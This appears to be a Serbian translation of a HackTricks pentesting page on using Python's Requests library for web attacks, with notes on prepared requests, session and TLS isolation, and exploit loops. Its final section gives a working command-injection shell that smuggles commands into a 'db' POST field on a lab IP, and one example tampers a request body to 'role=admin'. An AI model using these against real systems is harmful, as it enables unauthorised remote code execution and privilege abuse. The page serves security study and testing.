# <span class="translation-source-anchor" id="web-requests"></span>Veb zahtevi

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

Ovi primeri koriste dokumentovane argumente zahteva, svojstva odgovora, torke datoteka za višedelne zahteve i sesije u biblioteci Requests.<sup>[[1]](#references)</sup> Primeri sa `verify=False` isključuju proveru TLS sertifikata i treba ih koristiti samo u kontrolisanim testiranjima.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>Pripremljeni zahtevi za kontrolu sadržaja

`PreparedRequest` izlaže konačni URL, zaglavlja i kodirano telo pre slanja. Napravite ga pomoću `Session.prepare_request()` (umesto pomoću `Request.prepare()`) kada je potrebno primeniti kolačiće sesije ili autentifikaciju; kada pripremljeni tok treba i da poštuje podešavanja proxy servera/CA iz okruženja, izričito ih spojite pomoću `merge_environment_settings()`.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

Ovo je korisno kada je za eksploataciju potrebno nestandardno kodiranje ili kada se poredi konstruisani sadržaj zahteva sa zahtevom sačuvanim u `response.request`. Ovo nije alat za rad sa sirovim HTTP-om: Requests čuva zaglavlja u mapi koja ne razlikuje velika i mala slova, pa dodela dupliranog naziva zamenjuje prethodnu vrednost. Za neispravne linije zahteva ili različita duplirana polja `Content-Length`/`Transfer-Encoding` potrebna za [testove HTTP request smuggling napada](../../pentesting-web/http-request-smuggling/README.md), koristite alat za slanje nižeg nivoa.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>Izolacija sesija, implicitni akreditivi i TLS stanje

Sesija podrazumevano veruje konfiguraciji okruženja. Ako nije navedena eksplicitna autentifikacija, Requests može da preuzme Basic akreditive iz datoteke `.netrc`; može i da uveze konfiguraciju proxy servera i putanje do CA paketa iz promenljivih okruženja. Za skripte koje preuzimaju sadržaj sa URL-ova pod kontrolom napadača, isključite te implicitne ulaze i eksplicitno podesite samo predviđeni laboratorijski proxy/CA. U verzijama starijim od 2.32.4, zlonamerno sastavljen URL mogao je da dovede do izbora akreditiva iz `.netrc` za pogrešan host, dok je `Session.trust_env = False` dokumentovano zaobilazno rešenje kada nadogradnja nije moguća.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

Sesiju koja koristi `verify=False` držite odvojeno od sesija koje zahtevaju provereni TLS. U verzijama Requests-a starijim od 2.32.0, veza koja je prvi put otvorena sa `verify=False` mogla je da se ponovo koristi za kasnije zahteve ka istom izvoru, čak i kada je za te zahteve navedeno `verify=True`; nadogradnja rešava taj problem stanja skupa veza, ali izolacija takođe olakšava proveru skripti za eksploataciju.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>Pouzdane petlje za eksploataciju

Requests nema podrazumevano podešeno vremensko ograničenje. Vremensko ograničenje `(connect, read)` nije ukupan rok u realnom vremenu: komponenta za čitanje ograničava koliko dugo klijent čeka između primljenih bajtova. Isključite automatska preusmeravanja kada cilj kontroliše `Location`, a zatim proverite svaki korak pre slanja novog zahteva; ako su preusmeravanja omogućena, pregledajte `response.history`. Za velike ili zlonamerne odgovore koristite `stream=True`, obrađujte ih u ograničenim segmentima i zatvorite odgovor pomoću menadžera konteksta kako bi se veza iz skupa oslobodila.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>Python komanda za eksploataciju RCE ranjivosti

Petlja komandi izvodi potklasu Python klase `Cmd`; njen metod `default` obrađuje neprepoznate prefikse komandi, `cmdloop` raspoređuje ulazne redove, a `re.DOTALL` omogućava obrascu za izdvajanje da obuhvati više redova.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Interfejs za programere biblioteke Requests](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — Podrška za interpretere komandi orijentisane na redove](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — Operacije sa regularnim izrazima](https://docs.python.org/3/library/re.html)
- [4] [Requests je ranjiv na curenje akreditiva iz datoteke `.netrc` putem zlonamernih URL-ova](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Objekat Requests `Session` ne proverava zahteve nakon što je prvi zahtev poslat sa opcijom `verify=False`](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
